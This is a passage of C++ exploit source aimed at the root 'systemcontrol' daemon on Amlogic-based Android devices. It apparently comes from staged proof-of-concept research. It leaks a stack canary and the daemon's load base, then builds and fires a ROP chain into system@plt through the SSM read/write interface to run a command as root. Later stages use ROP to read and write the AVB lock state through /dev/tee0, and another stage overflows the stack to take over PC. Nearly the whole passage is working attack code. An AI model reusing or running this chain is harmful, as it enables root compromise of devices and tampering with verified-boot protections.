        rp.add("SSM_RESULT stage=3 rop=aborted precondition\n");
        return 9;
    }

    // IMPORTANT: the gadgets and system@plt live in the **daemon's**
    // /vendor/bin/systemcontrol mapping, whose load bias is the leaked
    // `pie_est` (derived from the sysSSMWriteNTypes saved LR). `base` is the
    // app-local libsysctl_v11.so base used only for vtable resolution and must
    // NOT be used for these addresses: a live run that used `base` made the
    // daemon jump to base+0x32ea4 (app-side address, unmapped in systemcontrol).
    const uint32_t daemon_base = static_cast<uint32_t>(pie_est);
    const uint32_t addr_pop8 =
        daemon_base + static_cast<uint32_t>(kOffRopPop8) + 1u;  // Thumb
    const uint32_t addr_call =
        daemon_base + static_cast<uint32_t>(kOffRopCall) + 1u;  // Thumb
    const uint32_t addr_system =
        daemon_base + static_cast<uint32_t>(kOffRopSystemPlt);  // ARM (even)
    uint8_t rop[kRopPayloadN];
    memset(rop, 0, sizeof(rop));
    auto put32 = [](uint8_t* p, int off, uint32_t v) {
        p[off + 0] = static_cast<uint8_t>(v & 0xff);
        p[off + 1] = static_cast<uint8_t>((v >> 8) & 0xff);
        p[off + 2] = static_cast<uint8_t>((v >> 16) & 0xff);
        p[off + 3] = static_cast<uint8_t>((v >> 24) & 0xff);
    };
    put32(rop, 0x00, 0x00000000u);
    put32(rop, 0x04, canary);
    put32(rop, 0x08, 0x00000000u);
    put32(rop, 0x0c, addr_pop8);
    put32(rop, 0x10, 0x00000000u);
    put32(rop, 0x14, 0x00000000u);
    put32(rop, 0x18, 0x00000000u);
    put32(rop, 0x1c, addr_system);
    put32(rop, 0x20, 0x00000000u);
    put32(rop, 0x24, 0x00000000u);
    put32(rop, 0x28, 0x00000000u);
    put32(rop, 0x2c, addr_call);
    memcpy(rop + kRopCmdOffset, kRopCmd, strlen(kRopCmd) + 1);
    rp.add("SSM_ROP_PAYLOAD daemon_base=0x%08x app_base=0x%08x canary=0x%08x N=%d "
           "cmd_len=%d pop8=0x%08x call=0x%08x system_plt=0x%08x cmd=\"%s\"\n",
           daemon_base, static_cast<uint32_t>(base), canary, kRopPayloadN,
           static_cast<int>(strlen(kRopCmd)), addr_pop8, addr_call, addr_system, kRopCmd);

    const bool rop_write_ok = hal_write_bytes(hal, rop, kRopPayloadN);
    uint32_t staged[kBackupWords];
    const bool staged_read_ok = hal_read_n_words(hal, staged, kBackupWords, 0);
    bool staged_ok = staged_read_ok;
    for (int i = 0; i < kBackupWords && staged_ok; ++i) {
        uint32_t expected = 0;
        memcpy(&expected, rop + i * 4, 4);
        if (staged[i] != expected) staged_ok = false;
    }
    rp.add("SSM_ROP_STAGE write_transport_ok=%d verify_ok=%d\n", rop_write_ok ? 1 : 0,
           staged_ok ? 1 : 0);
    if (!staged_ok) {
        uint8_t backup_bytes[kRopPayloadN];
        words_to_bytes_n(backup, kBackupWords, backup_bytes);
        hal_write_bytes(hal, backup_bytes, kRopPayloadN);
        rp.add("SSM_ROP_ABORT payload not staged\n");
        rp.add("SSM_RESULT stage=3 rop=aborted staging\n");
        return 10;
    }

    rp.add("SSM_ROP_FIRE calling sysSSMReadNTypes(0,%d,0)\n", kRopPayloadN);
    Return<int32_t> fire = hal.ssm_read(hal.self, kSsmIndex, kRopPayloadN, 0);
    const bool fire_ok = fire.isOk();
    const int32_t fire_val = fire.withDefault(0);
    rp.add("SSM_ROP_RETURN transport_ok=%d value=0x%08x\n", fire_ok ? 1 : 0,
           static_cast<uint32_t>(fire_val));

    // system() waits for the child before returning, then the daemon crashes at
    // 0x2d568 (deref of payload[0x68]) and init restarts it. Wait up to ~30 s.
    bool reconnected = false;
    int reconnect_attempt = 0;
    Hal h2{};
    for (int attempt = 1; attempt <= 120 && !reconnected; ++attempt) {
        reconnect_attempt = attempt;
        usleep(250000);
        ::android::sp<vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl> svc2_sp =
            vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl::getService(
            std::string("default"), false);
        // release() before any reassignment/scope exit: never decStrong the
        // mismatched RefBase object; the leaked strong ref keeps it alive.
        auto* cand_raw = svc2_sp.release();
        if (cand_raw == nullptr) continue;
        char quiet_buf[1] = {0};
        Reporter quiet(quiet_buf, sizeof(quiet_buf), true);
        Hal tmp{};
        if (!resolve_hal(cand_raw, base, quiet, tmp)) continue;
        if (tmp.read_sysfs == nullptr || tmp.write_bin == nullptr) continue;
        h2 = tmp;
        reconnected = true;
    }
    rp.add("SSM_ROP_RECONNECT attempts=%d ok=%d\n", reconnect_attempt, reconnected ? 1 : 0);

    // Verify the proof file through readSysfs on the restarted daemon.
    bool marker_ok = false;
    std::string marker_value;
    if (reconnected && h2.read_sysfs != nullptr) {
        std::string value;
        int code = -1;
        bool got = false;
        Return<void> rr = h2.read_sysfs(
            h2.self, hidl_string(kRopProofPath),
            [&](V1_0Result result, const hidl_string& data) {
                code = static_cast<int>(result);
                value.assign(data.c_str(), data.size());
                got = true;
            });
        const bool rok = rr.isOk();
        while (!value.empty() && (value.back() == '\n' || value.back() == '\r' ||
                                  value.back() == ' ' || value.back() == '\t')) {
            value.pop_back();
        }
        marker_value = value;
        marker_ok = rok && got && value == "ROP_PROOF_OK";
        rp.add("SSM_ROP_MARKER path=%s transport_ok=%d result=%d got=%d ok=%d value=\"%s\"\n",
               kRopProofPath, rok ? 1 : 0, code, got ? 1 : 0, marker_ok ? 1 : 0,
               marker_value.c_str());
    } else {
        rp.add("SSM_ROP_MARKER skipped (no reconnected service/readSysfs)\n");
    }

    bool probe_ok = true;
#if SSM_STAGE == 4
    // Stage 4: read back the /dev/tee0 + raw-block reachability probe file.
    {
        std::string probe_text;
        int probe_code = -1;
        bool probe_got = false;
        const bool probe_read = (reconnected && h2.read_sysfs != nullptr)
            ? hal_read_sysfs_string(h2, kRopProbePath, &probe_text, &probe_code, &probe_got)
            : false;
        probe_ok = probe_read && probe_text.find("tee_open_rw_rc=0") != std::string::npos;
        rp.add("SSM_TEE_PROBE_BEGIN transport_ok=%d result=%d got=%d size=%d\n",
               probe_read ? 1 : 0, probe_code, probe_got ? 1 : 0,
               static_cast<int>(probe_text.size()));
        if (probe_read) {
            rp.add("%s\n", sanitize_for_log(probe_text, 3800).c_str());
        }
        rp.add("SSM_TEE_PROBE_END\n");

        std::string blk_text;
        int blk_code = -1;
        bool blk_got = false;
        const bool blk_read = (reconnected && h2.read_sysfs != nullptr)
            ? hal_read_sysfs_string(h2, kRopBlkProbePath, &blk_text, &blk_code, &blk_got)
            : false;
        rp.add("SSM_BLK_PROBE transport_ok=%d result=%d got=%d size=%d value=\"%s\" "
               "hex=\"%s\"\n",
               blk_read ? 1 : 0, blk_code, blk_got ? 1 : 0,
               static_cast<int>(blk_text.size()),
               sanitize_for_log(blk_text, 64).c_str(), to_hex(blk_text, 32).c_str());
    }
#endif

    // Restore the N-byte backup through the restarted service and verify.
    bool rop_restored = false;
    if (reconnected && h2.write_bin != nullptr) {
        uint8_t backup_bytes[kRopPayloadN];
        words_to_bytes_n(backup, kBackupWords, backup_bytes);
        const bool rw = hal_write_bytes(h2, backup_bytes, kRopPayloadN);
        usleep(50000);
        uint32_t back[kBackupWords];
        const bool rr_ok = hal_read_n_words(h2, back, kBackupWords, 0);
        rop_restored = rr_ok && words_equal_n(back, backup, kBackupWords);
        rp.add("SSM_ROP_RESTORE write_transport_ok=%d read_ok=%d ok=%d\n", rw ? 1 : 0,
               rr_ok ? 1 : 0, rop_restored ? 1 : 0);
    } else {
        rp.add("SSM_ROP_RESTORE skipped (service not back)\n");
    }
    if (!rop_restored) {
        rp.add("SSM_WARN_RESTORE_FAILED after ROP: ssm_data[0..%d) may hold the ROP payload; "
               "reboot the unit to let system_control re-initialise\n",
               kRopPayloadN);
    }
#if SSM_STAGE == 4
    rp.add("SSM_RESULT stage=4 rop=%s marker=%s probe=%s restored=%d\n",
           marker_ok ? "ok" : "failed",
           marker_ok ? "ROP_PROOF_OK"
                     : (marker_value.empty() ? "absent" : "unexpected"),
           probe_ok ? "ok" : "failed", rop_restored ? 1 : 0);
#else
    rp.add("SSM_RESULT stage=3 rop=%s marker=%s restored=%d\n", marker_ok ? "ok" : "failed",
           marker_ok ? "ROP_PROOF_OK"
                     : (marker_value.empty() ? "absent" : "unexpected"),
           rop_restored ? 1 : 0);
#endif
    return (marker_ok && rop_restored && probe_ok) ? 0 : 12;
#elif SSM_STAGE == 5 || SSM_STAGE == 6
    // ======== Stage 5/6: /dev/tee0 AVB TA lock-state via ROP ==================
    // Stage 5: READ_LOCK_STATE  (func=2, VALUE_OUTPUT, a=~0) — read-only.
    // Stage 6: WRITE_LOCK_STATE (func=3, VALUE_INPUT,  a=0)  — locked/green
    //          unit only, explicit approval required. Same 2536-byte layout;
    //          only the INVOKE func/attr/a fields differ.
    if (!sentinel_ok || !lr_plausible) {
        uint8_t head[16];
        words_to_bytes_n(backup, 4, head);
        hal_write_bytes(hal, head, 16);
        rp.add("%s_ABORT leak not plausible sentinel_ok=%d plausible=%d\n", kTeeTag,
               sentinel_ok ? 1 : 0, lr_plausible ? 1 : 0);
        rp.add("SSM_RESULT stage=%d tee=aborted reason=leak restored=0\n", kTeeStage);
        return 9;
    }
    if (hal.read_sysfs_ori == nullptr && hal.read_sysfs == nullptr) {
        uint8_t head[16];
        words_to_bytes_n(backup, 4, head);
        hal_write_bytes(hal, head, 16);
        rp.add("%s_ABORT neither readSysfsOri nor readSysfs slot resolved\n", kTeeTag);
        rp.add("SSM_RESULT stage=%d tee=aborted reason=vtable restored=0\n", kTeeStage);
        return 9;
    }

    uint8_t tee_payload[ssm_stage5::kPayloadSize];
    if (!ssm_stage5::stage5_build_payload_mode(static_cast<uint32_t>(pie_est), canary,
                                               kTeeMode, tee_payload)) {
        uint8_t head[16];
        words_to_bytes_n(backup, 4, head);
        hal_write_bytes(hal, head, 16);
        rp.add("%s_ABORT payload builder failed\n", kTeeTag);
        rp.add("SSM_RESULT stage=%d tee=aborted reason=builder restored=0\n", kTeeStage);
        return 9;
    }
    rp.add("%s_PAYLOAD daemon_base=0x%08x canary=0x%08x N=%d mode=%s func=%u\n", kTeeTag,
           static_cast<uint32_t>(pie_est), canary, ssm_stage5::kPayloadSize, kTeeModeName,
           static_cast<unsigned>(ssm_stage5::stage5_invoke_func(kTeeMode)));

    const bool tee_write_ok = hal_write_bytes(hal, tee_payload, ssm_stage5::kPayloadSize);
    uint32_t tee_staged[ssm_stage5::kPayloadWords];
    bool tee_staged_ok = hal_read_n_words(hal, tee_staged, ssm_stage5::kPayloadWords, 0);
    if (tee_staged_ok) {
        for (int i = 0; i < ssm_stage5::kPayloadWords; ++i) {
            uint32_t expected = 0;
            memcpy(&expected, tee_payload + i * 4, 4);
            if (tee_staged[i] != expected) {
                tee_staged_ok = false;
                break;
            }
        }
    }
    rp.add("%s_STAGE write_transport_ok=%d verify_ok=%d\n", kTeeTag, tee_write_ok ? 1 : 0,
           tee_staged_ok ? 1 : 0);
    if (!tee_staged_ok) {
        uint8_t bk[ssm_stage5::kPayloadSize];
        words_to_bytes_n(backup, kBackupWords, bk);
        hal_write_bytes(hal, bk, ssm_stage5::kPayloadSize);
        rp.add("%s_ABORT payload not staged; original bytes restore attempted\n", kTeeTag);
        rp.add("SSM_RESULT stage=%d tee=aborted reason=stage restored=0\n", kTeeStage);
        return 10;
    }

    rp.add("%s_FIRE calling sysSSMReadNTypes(0,%d,0)\n", kTeeTag, ssm_stage5::kPayloadSize);
    Return<int32_t> fire5 = hal.ssm_read(hal.self, kSsmIndex, ssm_stage5::kPayloadSize, 0);
    const bool fire5_ok = fire5.isOk();
    const int32_t fire5_val = fire5.withDefault(0);
    rp.add("%s_RETURN transport_ok=%d value=0x%08x\n", kTeeTag, fire5_ok ? 1 : 0,
           static_cast<uint32_t>(fire5_val));

    // The chain ends by writing 4 bytes to tee_result and then jumping to
    // 0x41414141; systemcontrol crashes and init restarts it. Wait up to ~30 s.
    bool reconnected = false;
    int reconnect_attempt = 0;
    Hal h2{};
    for (int attempt = 1; attempt <= 120 && !reconnected; ++attempt) {
        reconnect_attempt = attempt;
        usleep(250000);
        ::android::sp<vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl> svc2_sp =
            vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl::getService(
                std::string("default"), false);
        auto* cand_raw = svc2_sp.release();
        if (cand_raw == nullptr) continue;
        char quiet_buf[1] = {0};
        Reporter quiet(quiet_buf, sizeof(quiet_buf), true);
        Hal tmp{};
        if (!resolve_hal(cand_raw, base, quiet, tmp)) continue;
        if (tmp.write_bin == nullptr) continue;
        if (tmp.read_sysfs_ori == nullptr && tmp.read_sysfs == nullptr) continue;
        h2 = tmp;
        reconnected = true;
    }
    rp.add("%s_RECONNECT attempts=%d ok=%d\n", kTeeTag, reconnect_attempt,
           reconnected ? 1 : 0);

    // Read /mnt/vendor/param/pq/tee_result via readSysfsOri (raw bytes up to
    // the first NUL), falling back to readSysfs (lossy) if the slot was not
    // resolved. The ROP writes 4 bytes from invoke+32 (params[0].a):
    //   00 00 00 00 -> lock state 0 (readSysfsOri returns empty, strcpy stops
    //                  at the first NUL; also what a missing file looks like)
    //   01 00 00 00 -> lock state 1 (readSysfsOri returns one byte 0x01)
    //   ff ff ff ff -> open/ioctl failure sentinel (params[0].a stayed ~0)
    std::string raw;
    int ori_code = -1;
    bool ori_got = false;
    bool ori_ok = false;
    bool used_ori = false;
    if (reconnected) {
        if (h2.read_sysfs_ori != nullptr) {
            used_ori = true;
            ori_ok = hal_read_sysfs_ori_string(h2, kStage5ResultPath, &raw, &ori_code, &ori_got);
        } else if (h2.read_sysfs != nullptr) {
            ori_ok = hal_read_sysfs_string(h2, kStage5ResultPath, &raw, &ori_code, &ori_got);
        }
    }
    std::string lossy;
    int lossy_code = -1;
    bool lossy_got = false;
    bool lossy_ok = false;
    if (reconnected && h2.read_sysfs != nullptr) {
        lossy_ok = hal_read_sysfs_string(h2, kStage5ResultPath, &lossy, &lossy_code, &lossy_got);
    }
    const std::string raw_hex = to_hex(raw, 16);

    const char* tee_state = "unknown";
    if (reconnected && ori_ok) {
        if (raw.empty()) {
            tee_state = "0";
        } else if (raw.size() >= 4 && static_cast<uint8_t>(raw[0]) == 0xff &&
                   static_cast<uint8_t>(raw[1]) == 0xff &&
                   static_cast<uint8_t>(raw[2]) == 0xff &&
                   static_cast<uint8_t>(raw[3]) == 0xff) {
            tee_state = "fail";
        } else if (raw.size() == 1 && static_cast<uint8_t>(raw[0]) == 0x01) {
            tee_state = "1";
        } else if (raw.size() >= 4 && static_cast<uint8_t>(raw[0]) == 0x00 &&
                   static_cast<uint8_t>(raw[1]) == 0x00 &&
                   static_cast<uint8_t>(raw[2]) == 0x00 &&
                   static_cast<uint8_t>(raw[3]) == 0x00) {
            tee_state = "0";
        } else if (raw.size() >= 4 && static_cast<uint8_t>(raw[0]) == 0x01 &&
                   static_cast<uint8_t>(raw[1]) == 0x00 &&
                   static_cast<uint8_t>(raw[2]) == 0x00 &&
                   static_cast<uint8_t>(raw[3]) == 0x00) {
            tee_state = "1";
        }
    }
    rp.add("SSM_TEE_RESULT_A source=%s transport_ok=%d result=%d got=%d len=%d raw=%s "
           "state=%s\n",
           used_ori ? "readSysfsOri" : "readSysfs", ori_ok ? 1 : 0, ori_code,
           ori_got ? 1 : 0, static_cast<int>(raw.size()), raw_hex.c_str(), tee_state);
    rp.add("SSM_TEE_RESULT_B source=readSysfs transport_ok=%d result=%d got=%d len=%d "
           "value=\"%s\"\n",
           lossy_ok ? 1 : 0, lossy_code, lossy_got ? 1 : 0, static_cast<int>(lossy.size()),
           sanitize_for_log(lossy, 32).c_str());

    // Restore the 2536-byte backup through the restarted service and verify.
    bool tee_restored = false;
    if (reconnected && h2.write_bin != nullptr) {
        uint8_t bk[ssm_stage5::kPayloadSize];
        words_to_bytes_n(backup, kBackupWords, bk);
        const bool rw = hal_write_bytes(h2, bk, ssm_stage5::kPayloadSize);
        usleep(50000);
        uint32_t back[ssm_stage5::kPayloadWords];
        const bool rr_ok = hal_read_n_words(h2, back, kBackupWords, 0);
        tee_restored = rr_ok && words_equal_n(back, backup, kBackupWords);
        rp.add("SSM_TEE_RESTORE write_transport_ok=%d read_ok=%d ok=%d\n", rw ? 1 : 0,
               rr_ok ? 1 : 0, tee_restored ? 1 : 0);
    } else {
        rp.add("SSM_TEE_RESTORE skipped (service not back)\n");
    }
    if (!tee_restored) {
        rp.add("SSM_WARN_RESTORE_FAILED after stage %d: ssm_data[0..%d) may hold the TEE "
               "payload; reboot the unit to let system_control re-initialise\n",
               kTeeStage, ssm_stage5::kPayloadSize);
    }
    bool tee_state_ok =
        (strcmp(tee_state, "0") == 0 || strcmp(tee_state, "1") == 0);
#if SSM_STAGE == 6
    // WRITE_LOCK_STATE: params[0].a is VALUE_INPUT 0, so a zeroed tee_result
    // is expected and does not by itself prove the TA accepted the write.
    // Require the result file to be present (lossy read non-empty); lock
    // state 1 must then be confirmed with the stage-5 READ build.
    rp.add("SSM_TEE6_NOTE tee_result=params[0].a after WRITE INVOKE (VALUE_INPUT 0); "
           "confirm lock state=1 with the stage-5 READ build\n");
    tee_state_ok = tee_state_ok && !lossy.empty();
#endif
    rp.add("SSM_RESULT stage=%d tee=%s state=%s restored=%d\n", kTeeStage, kTeeKind,
           tee_state, tee_restored ? 1 : 0);
    return (tee_restored && tee_state_ok) ? 0 : 12;
#else
    uint8_t orig_bytes[16];
    words_to_bytes(backup, orig_bytes);
    const bool restore_write_ok = hal_write_bytes(hal, orig_bytes, 16);
    uint32_t after_restore[4] = {0, 0, 0, 0};
    const bool restore_read_ok = hal_read_words(hal, after_restore, 0);
    const bool restored = restore_read_ok && words_equal(after_restore, backup);
    rp.add("SSM_RESTORE write_transport_ok=%d read_ok=%d ok=%d w0=0x%08x w1=0x%08x "
           "w2=0x%08x w3=0x%08x\n",
           restore_write_ok ? 1 : 0, restore_read_ok ? 1 : 0, restored ? 1 : 0,
           after_restore[0], after_restore[1], after_restore[2], after_restore[3]);
    if (!restored) {
        rp.add("SSM_WARN_RESTORE_FAILED ssm_data[0..16) may not match original bytes\n");
    }

#if SSM_STAGE == 1
        rp.add("SSM_RESULT stage=1 leak=%s canary=0x%08x saved_lr=0x%08x pie_base=0x%08x "
               "restored=%d\n",
               (sentinel_ok && leak_read_ok) ? "ok" : "failed", canary, saved_lr, pie_est,
               restored ? 1 : 0);
        return restored ? 0 : 6;
#else

    // ---- Stage 2: overflow (separate build; destructive to the root daemon) --
    uint32_t payload[4];
#if SSM_OVERFLOW_MODE == 2
    // Correct canary, poisoned saved LR -> post-epilogue PC control (0x41414141).
    payload[0] = 0x00000000u;
    payload[1] = canary;
    payload[2] = 0x00000000u;
    payload[3] = 0x41414141u;
#else
    // Wrong canary -> __stack_chk_fail / abort in system_control.
    payload[0] = 0x00000000u;
    payload[1] = canary ^ 1u;
    payload[2] = 0x00000000u;
    payload[3] = saved_lr;
#endif
    uint8_t payload_bytes[16];
    words_to_bytes(payload, payload_bytes);
    const bool stage_write_ok = hal_write_bytes(hal, payload_bytes, 16);
    uint32_t staged[4] = {0, 0, 0, 0};
    const bool staged_read_ok = hal_read_words(hal, staged, 0);
    const bool staged_ok = staged_read_ok && words_equal(staged, payload);
    rp.add("SSM_OVERFLOW_PAYLOAD mode=%d write_transport_ok=%d staged_ok=%d w0=0x%08x "
           "w1=0x%08x w2=0x%08x w3=0x%08x\n",
           SSM_OVERFLOW_MODE, stage_write_ok ? 1 : 0, staged_ok ? 1 : 0, staged[0], staged[1],
           staged[2], staged[3]);
    if (!staged_ok) {
        rp.add("SSM_OVERFLOW_ABORT payload not staged; ssm_data left at original? "
               "(restored=%d)\n",
               restored ? 1 : 0);
        return 7;
    }

    rp.add("SSM_OVERFLOW_INVOKE calling sysSSMReadNTypes(0,16,0)\n");
    Return<int32_t> ov = hal.ssm_read(hal.self, kSsmIndex, 16, 0);
    const bool ov_ok = ov.isOk();
    const int32_t ov_val = ov.withDefault(0);
    rp.add("SSM_OVERFLOW_RETURN transport_ok=%d value=0x%08x\n", ov_ok ? 1 : 0,
           static_cast<uint32_t>(ov_val));
    if (ov_ok) {
        rp.add("SSM_OVERFLOW_NOTE transport_ok=1: the root daemon stayed up; the overflow may "
               "not have fired\n");
    }

    // The daemon may be restarted by init after the abort. Reconnect and try to
    // restore the original ssm_data bytes; verify by 4-byte reads.
    bool restore_after = false;
    int restore_attempt = 0;
    for (int attempt = 1; attempt <= 20 && !restore_after; ++attempt) {
        restore_attempt = attempt;
        usleep(250000);
        ::android::sp<vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl> svc2_sp =
            vendor::amlogic::hardware::systemcontrol::V1_1::ISystemControl::getService(
                std::string("default"), false);
        // release() so the sp never decStrongs this mismatched RefBase object.
        auto* cand_raw = svc2_sp.release();
        if (cand_raw == nullptr) continue;
        char quiet_buf[1] = {0};
        Reporter quiet(quiet_buf, sizeof(quiet_buf), true);
        Hal h2{};
        if (!resolve_hal(cand_raw, base, quiet, h2)) continue;
        uint8_t orig_bytes2[16];
        words_to_bytes(backup, orig_bytes2);
        hal_write_bytes(h2, orig_bytes2, 16);
        usleep(50000);
        uint32_t back[4] = {0, 0, 0, 0};
        if (hal_read_words(h2, back, 0) && words_equal(back, backup)) {
            restore_after = true;
        }
    }
    rp.add("SSM_OVERFLOW_RESTORE ok=%d attempts=%d\n", restore_after ? 1 : 0, restore_attempt);
    if (!restore_after) {
        rp.add("SSM_WARN_RESTORE_FAILED after overflow: ssm_data[0..16) may hold the overflow "
               "frame; reboot the unit to let system_control re-initialise\n");
    }
    rp.add("SSM_RESULT stage=2 overflow_mode=%d transport_ok=%d restored=%d\n",
           SSM_OVERFLOW_MODE, ov_ok ? 1 : 0, restore_after ? 1 : 0);
    return restore_after ? 0 : 8;
#endif
#endif
#endif
}

#ifndef SSM_JNI_ONLY
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        static const char kPrefix[] = "--drop-uid=";
        if (strncmp(argv[i], kPrefix, sizeof(kPrefix) - 1) == 0) {
            uid_t uid = static_cast<uid_t>(atoi(argv[i] + sizeof(kPrefix) - 1));
            if (uid == 0) continue;
            setgroups(0, nullptr);
            if (setgid(uid) != 0 || setuid(uid) != 0) {
                fprintf(stderr, "SSM_WARN could not drop to uid %d: %s\n", static_cast<int>(uid),
                        strerror(errno));
            }
        }
    }
    char buf[16384];
    ssm_run(buf, sizeof(buf));
    fputs(buf, stdout);
    fflush(stdout);
    return 0;
}
#endif